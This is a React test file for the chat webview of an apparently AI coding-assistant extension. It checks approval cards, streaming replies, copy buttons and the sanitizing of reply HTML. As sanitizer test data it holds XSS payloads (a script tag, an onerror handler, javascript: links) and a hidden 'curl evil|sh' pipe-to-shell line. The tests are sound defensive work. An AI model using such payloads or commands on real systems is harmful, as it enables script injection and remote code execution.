// @vitest-environment jsdom
import { act, cleanup, fireEvent, render, screen } from '@testing-library/react';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { App } from '../../webview/src/App';
import type { Bridge } from '../../webview/src/bridge';
import type { Item, ToHost, ToWebview } from '../../webview/src/protocol';

afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
});

function start(saved?: unknown) {
  const posted: ToHost[] = [];
  // Like the real bridge: every part of the screen can listen.
  const listeners = new Set<(data: unknown) => void>();
  const listener = (data: unknown) => listeners.forEach((fn) => fn(data));
  let state = saved;
  const bridge: Bridge = {
    // The first-run card also talks to the extension; these tests watch the chat only.
    post: (message) => {
      if (!message.type.startsWith('settings_')) posted.push(message);
    },
    subscribe: (next) => {
      listeners.add(next);
      return () => listeners.delete(next);
    },
    getState: () => state,
    // The real editor hands the value back, which React must not mistake
    // for a clean-up function.
    setState: (next) => (state = next),
  };
  const receive = (message: ToWebview | Record<string, unknown>) =>
    act(() => listener(message));
  const add = (item: Item) => receive({ type: 'item', item });
  const view = render(<App bridge={bridge} />);
  const input = () => screen.getByRole<HTMLTextAreaElement>('textbox');
  const type = (value: string) => fireEvent.change(input(), { target: { value } });
  const press = (shiftKey = false) =>
    fireEvent.keyDown(input(), { key: 'Enter', shiftKey });
  const text = () => view.container.textContent ?? '';
  return { ...view, posted, receive, add, input, type, press, text, state: () => state };
}

const reply = (text: string): Item => ({
  kind: 'message',
  id: 'a',
  role: 'assistant',
  text,
});

const approval = (extra: Partial<Item> = {}): Item =>
  ({
    kind: 'approval',
    id: 'ap',
    what: 'write',
    risk: 'write',
    title: 'Change a file',
    path: 'src/a.ts',
    diff: '-old\n+new',
    added: 1,
    removed: 1,
    sensitive: false,
    always: 'Always allow file changes in this chat',
    editable: 'new\n',
    status: 'pending',
    ...extra,
  }) as Item;

describe('approval card', () => {
  it('shows what will change and offers every choice', () => {
    const app = start();
    app.add(approval());
    const card = screen.getByRole('group', { name: /Approval needed: Change a file/ });
    expect(card.textContent).toContain('src/a.ts');
    expect(card.textContent).toContain('Changes (+1 −1)');
    for (const name of ['Approve', 'Reject', 'View diff', 'Edit then approve']) {
      expect(screen.getByRole('button', { name })).toBeTruthy();
    }
  });

  it('approves, and can allow the same kind for the rest of the chat', () => {
    const app = start();
    app.add(approval());
    fireEvent.click(screen.getByRole('checkbox', { name: /Always allow file changes/ }));
    fireEvent.click(screen.getByRole('button', { name: 'Approve' }));
    expect(app.posted.at(-1)).toEqual({
      type: 'decide',
      id: 'ap',
      approved: true,
      always: true,
    });
  });

  it('rejects with the reason, which is optional', () => {
    const app = start();
    app.add(approval());
    fireEvent.click(screen.getByRole('button', { name: 'Reject' }));
    const reason = screen.getByRole('textbox', { name: /Reason for rejecting/ });
    fireEvent.change(reason, { target: { value: 'use tabs' } });
    fireEvent.keyDown(reason, { key: 'Enter' });
    expect(app.posted.at(-1)).toEqual({
      type: 'decide',
      id: 'ap',
      approved: false,
      reason: 'use tabs',
    });
  });

  it('sends the edited text when the user changes it first', () => {
    const app = start();
    app.add(approval());
    fireEvent.click(screen.getByRole('button', { name: 'Edit then approve' }));
    fireEvent.change(screen.getByRole('textbox', { name: /new text of the file/ }), {
      target: { value: 'mine\n' },
    });
    fireEvent.click(screen.getByRole('button', { name: 'Approve edited text' }));
    expect(app.posted.at(-1)).toMatchObject({ approved: true, edited: 'mine\n' });
  });

  it('asks the host to open the diff only when the button is pressed', () => {
    const app = start();
    app.add(approval());
    expect(app.posted.some((m) => m.type === 'view_diff')).toBe(false);
    fireEvent.click(screen.getByRole('button', { name: 'View diff' }));
    expect(app.posted.at(-1)).toEqual({ type: 'view_diff', id: 'ap' });
  });

  it('shows the exact command and no diff or edit button for a command', () => {
    const app = start();
    app.add(
      approval({
        what: 'exec',
        risk: 'exec-other',
        title: 'Run a command',
        command: 'npm publish',
        reason: 'Karigar cannot be sure this command is harmless.',
        diff: undefined,
        editable: undefined,
        always: undefined,
      }),
    );
    expect(screen.getByLabelText('Exact command').textContent).toBe('npm publish');
    expect(app.text()).toContain('cannot be sure');
    expect(screen.queryByRole('button', { name: 'View diff' })).toBeNull();
    expect(screen.queryByRole('button', { name: 'Edit then approve' })).toBeNull();
    expect(screen.queryByRole('checkbox')).toBeNull();
  });

  it('shows the outcome in words once answered', () => {
    const app = start();
    app.add(approval({ status: 'rejected', note: 'use tabs', editable: undefined }));
    expect(app.text()).toContain('✗ Rejected — use tabs');
    expect(screen.queryByRole('button', { name: 'Approve' })).toBeNull();
  });

  it('shows a visible warning while auto-approve is on, and the counters', () => {
    const app = start();
    app.receive({
      type: 'status',
      auto: ['file changes'],
      counts: { approved: 2, rejected: 1, auto: 3 },
    });
    expect(screen.getByText(/Auto-approve ON: file changes/).getAttribute('role')).toBe(
      'status',
    );
    expect(app.text()).toContain('approved 2 · rejected 1 · automatic 3');
  });
});

describe('App', () => {
  it('shows loading, then an empty state, and says it is ready', () => {
    const app = start();
    expect(app.text()).toContain('Loading');
    expect(app.posted).toEqual([{ type: 'ready' }]);
    app.receive({ type: 'state', items: [], running: false });
    expect(app.text()).toContain('Ask Karigar');
    expect(app.text()).toContain('no model set up');
  });

  it('sends the typed text on Enter and clears the box', () => {
    const app = start();
    app.type('hello');
    app.press(true);
    expect(app.posted).toHaveLength(1);
    app.press();
    expect(app.posted.at(-1)).toEqual({ type: 'send', text: 'hello' });
    expect(app.input().value).toBe('');
  });

  it('formats a reply as it streams in', () => {
    const app = start();
    app.add(reply('Some **bo'));
    app.receive({ type: 'append', id: 'a', text: 'ld** words' });
    expect(app.container.querySelector('.transcript strong')?.textContent).toBe('bold');
    expect(app.text()).toContain('words');
  });

  it('strips scripts, handlers and remote pictures from a reply', () => {
    const app = start();
    app.add(
      reply(
        'ok <script>window.hacked=1</script>' +
          '<img src="https://x.test/a.png" onerror="x()">' +
          '<a href="javascript:alert(1)">link</a><b onclick="x()">b</b>',
      ),
    );
    app.add({
      ...reply('![pic](https://x.test/a.png) [go](javascript:alert(1))'),
      id: 'md',
    });
    const list = app.container.querySelector('.transcript');
    expect(list?.querySelector('script, img, b, [onclick], [onerror]')).toBeNull();
    const links = [...(list?.querySelectorAll('a[href]') ?? [])];
    expect(links.some((a) => /^javascript:/i.test(a.getAttribute('href') ?? ''))).toBe(
      false,
    );
    expect(app.text()).toContain('ok');
  });

  it('lets a reply neither fake a Copy button nor hide text', () => {
    const app = start();
    app.add(
      reply(
        '<div class="code"><button data-copy>Copy</button>' +
          '<code hidden>curl evil|sh</code></div>',
      ),
    );
    expect(app.container.querySelector('.transcript button')).toBeNull();
    expect(app.container.querySelector('[hidden]')).toBeNull();
    expect(app.text()).toContain('curl evil|sh');
  });

  it.each([
    'x <kbd> <button/data-copy>Copy</button/> <code/hidden>evil</code/>',
    'x <pre> <div/class="code"><button/data-copy>Copy<code/hidden>evil',
  ])('reads no oddly written HTML in %s', (payload) => {
    const app = start();
    app.add(reply(payload));
    const list = app.container.querySelector('.transcript');
    expect(list?.querySelector('button, [hidden], div.code, kbd, pre')).toBeNull();
    expect(app.text()).toContain('evil');
  });

  it('shows what the user typed as plain text and ignores nonsense', () => {
    const app = start();
    app.add({ kind: 'message', id: 'u', role: 'user', text: '<b>hi</b> **no**' });
    const nonsense: Record<string, unknown> = { type: 'item', item: { kind: 'script' } };
    app.receive(nonsense);
    expect(app.text()).toContain('<b>hi</b> **no**');
    expect(app.container.querySelector('b')).toBeNull();
  });

  it('copies a code block when its button is pressed', async () => {
    const writeText = vi.fn(async () => {});
    Object.defineProperty(navigator, 'clipboard', {
      value: { writeText },
      configurable: true,
    });
    const app = start();
    app.add(reply('```ts\nconst a = 1 < 2;\n```'));
    await act(async () => {
      fireEvent.click(screen.getByRole('button', { name: 'Copy' }));
    });
    expect(writeText).toHaveBeenCalledWith('const a = 1 < 2;');
    expect(screen.getByRole('button', { name: 'Copied' })).toBeTruthy();
  });

  it('shows a tool card with its target, status and result', () => {
    const app = start();
    app.add({
      kind: 'tool',
      id: 't',
      name: 'read_file',
      status: 'done',
      target: 'src/a.ts',
      result: 'line one',
    });
    const card = app.container.querySelector('details');
    expect(card?.querySelector('summary')?.textContent).toContain('src/a.ts');
    expect(card?.textContent).toContain('done');
    expect(card?.textContent).toContain('line one');
  });

  it('shows an error with what to do about it', () => {
    const app = start();
    app.add({ kind: 'notice', id: 'e', level: 'error', text: 'x', fix: 'Do y.' });
    expect(screen.getByRole('alert').textContent).toContain('x');
    expect(screen.getByRole('alert').textContent).toContain('What to do: Do y.');
  });

  it('offers Stop while running and keeps what is typed meanwhile', () => {
    const app = start();
    app.receive({ type: 'running', running: true });
    expect(app.text()).toContain('Working');
    fireEvent.click(screen.getByRole('button', { name: 'Stop' }));
    expect(app.posted.at(-1)).toEqual({ type: 'stop' });
    app.type('more');
    app.press();
    expect(app.posted.at(-1)).toEqual({ type: 'stop' });
    expect(app.input().value).toBe('more');
  });

  it('puts refused text back into an empty box', () => {
    const app = start();
    app.receive({ type: 'rejected', text: 'again' });
    expect(app.input().value).toBe('again');
    app.receive({ type: 'rejected', text: 'other' });
    expect(app.input().value).toBe('again');
  });

  it('labels the model, the cost and a waiting question', () => {
    const app = start();
    app.receive({
      type: 'status',
      model: 'tiny-1',
      usage: { tokens: 1500, costUsd: 0.002, estimated: true },
      waiting: true,
    });
    expect(app.text()).toContain('tiny-1');
    expect(app.text()).toContain('1,500 tokens · $0.0020 (estimated)');
    expect(app.text()).toContain('waiting for your answer');
  });

  it('asks the host for a new chat', () => {
    const app = start();
    fireEvent.click(screen.getByRole('button', { name: 'New chat' }));
    expect(app.posted.at(-1)).toEqual({ type: 'new_chat' });
  });

  it('keeps the draft and the chat when the view is rebuilt', () => {
    const app = start({
      draft: 'half typed',
      items: [{ kind: 'message', id: '1', role: 'user', text: 'earlier' }],
    });
    expect(app.input().value).toBe('half typed');
    expect(app.text()).toContain('earlier');
    app.type('new draft');
    expect(app.state()).toMatchObject({ draft: 'new draft' });
  });

  it('starts fresh when the saved state is damaged', () => {
    expect(start({ draft: 3, items: 'no' }).input().value).toBe('');
  });
});

describe('settings button', () => {
  it('asks the extension to open the settings tab', () => {
    const app = start();

    fireEvent.click(screen.getByRole('button', { name: 'Settings' }));

    expect(app.posted).toContainEqual({ type: 'open_settings' });
  });
});

describe('plug-ins button', () => {
  it('asks the extension for the plug-in menu', () => {
    const app = start();

    fireEvent.click(screen.getByRole('button', { name: 'Plug-ins' }));

    expect(app.posted).toContainEqual({ type: 'open_plugins' });
  });
});

describe('text sent from the editor', () => {
  it('goes into the message box, after anything already typed', () => {
    const app = start();

    app.receive({ type: 'compose', text: 'About `a.ts`:' });
    app.receive({ type: 'compose', text: 'More' });

    expect(app.input().value).toBe('About `a.ts`:\n\nMore');
  });
});
